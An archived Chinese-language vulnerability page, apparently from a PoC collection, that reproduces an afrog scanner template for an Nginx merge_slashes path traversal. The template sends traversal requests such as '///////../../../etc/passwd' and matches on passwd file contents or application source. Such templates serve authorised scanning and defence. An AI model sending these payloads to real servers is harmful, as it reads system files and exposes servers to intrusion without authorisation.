---
title: 'nginx-merge-slashes-path-traversal: Nginx Merge Slashes Path Traversal'
cve: ''
severity: 中危
type: ''
vendor: f5
product: NGINX
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nginx-merge-slashes-path-traversal.yaml
biupoc_url: https://poc.biu.life/ti/7nL4m35iG2nANEFjZWQS2i28J7SdMsQC55Z3YBkXwCxrxsJlzWBM6z_SznemKGXY34kZUO_a8sYEFZih0-LS1c1NYhBaw0dcS0mRfcPR0A
references:
- https://medium.com/@0nlymohammed/nginx-merge-slashes-path-traversal-bc3793fc1594
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-merge-slashes-path-traversal.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/nginx_merge_slashes_path_traversal/
- https://medium.com/appsflyerengineering/nginx-may-be-protecting-your-applications-from-traversal-attacks-without-you-even-knowing-b08f882fd43d
- https://gixy.io/plugins/merge_slashes_on/
- https://davidhamann.de/2022/08/14/nginx-alias-traversal/
- https://www.acunetix.com/vulnerabilities/web/path-traversal-via-misconfigured-nginx-alias/
- https://blog.detectify.com/industry-insights/common-nginx-misconfigurations-that-leave-your-web-server-ope-to-attack/
- https://joshua.hu/proxy-pass-nginx-decoding-normalizing-url-path-dangerous
- https://nginx.org/en/docs/http/ngx_http_core_module.html#merge_slashes
---

# nginx-merge-slashes-path-traversal: Nginx Merge Slashes Path Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7nL4m35iG2nANEFjZWQS2i28J7SdMsQC55Z3YBkXwCxrxsJlzWBM6z_SznemKGXY34kZUO_a8sYEFZih0-LS1c1NYhBaw0dcS0mRfcPR0A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：NGINX
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in the remote Nginx server could cause the server to merge slashslash together causing what should have protected the web site from a directory traversal vulnerability into a vulnerable server.

## PoC

```yaml
id: nginx-merge-slashes-path-traversal

info:
  name: Nginx Merge Slashes Path Traversal
  author: dhiyaneshDk
  severity: medium
  description: |-
    A vulnerability in the remote Nginx server could cause the server to merge slashslash together causing what should have protected the web site from a directory traversal vulnerability into a vulnerable server.
  reference:
    - https://github.com/detectify/ugly-duckling/blob/master/modules/crowdsourced/nginx-merge-slashes-path-traversal.json
    - https://medium.com/appsflyer/nginx-may-be-protecting-your-applications-from-traversal-attacks-without-you-even-knowing-b08f882fd43d
  tags: nginx,traversal,fileread
  created: 2023/09/05

rules:
  r0:
    request:
      method: GET
      path: ///////../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /static///////../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r2:
    request:
      method: GET
      path: ///../app.js
    expression: response.status == 200 && response.body.bcontains(b'app.listen')
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_nginx-merge-slashes-path-traversal-nginx-merge-slashes-path-traversal.yaml`](../../pocs/2025/2025_nginx-merge-slashes-path-traversal-nginx-merge-slashes-path-traversal.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nginx-merge-slashes-path-traversal.yaml
- https://medium.com/@0nlymohammed/nginx-merge-slashes-path-traversal-bc3793fc1594
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-merge-slashes-path-traversal.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/nginx_merge_slashes_path_traversal/
- https://medium.com/appsflyerengineering/nginx-may-be-protecting-your-applications-from-traversal-attacks-without-you-even-knowing-b08f882fd43d
- https://gixy.io/plugins/merge_slashes_on/
- https://davidhamann.de/2022/08/14/nginx-alias-traversal/
- https://www.acunetix.com/vulnerabilities/web/path-traversal-via-misconfigured-nginx-alias/
- https://blog.detectify.com/industry-insights/common-nginx-misconfigurations-that-leave-your-web-server-ope-to-attack/
- https://joshua.hu/proxy-pass-nginx-decoding-normalizing-url-path-dangerous
- https://nginx.org/en/docs/http/ngx_http_core_module.html#merge_slashes
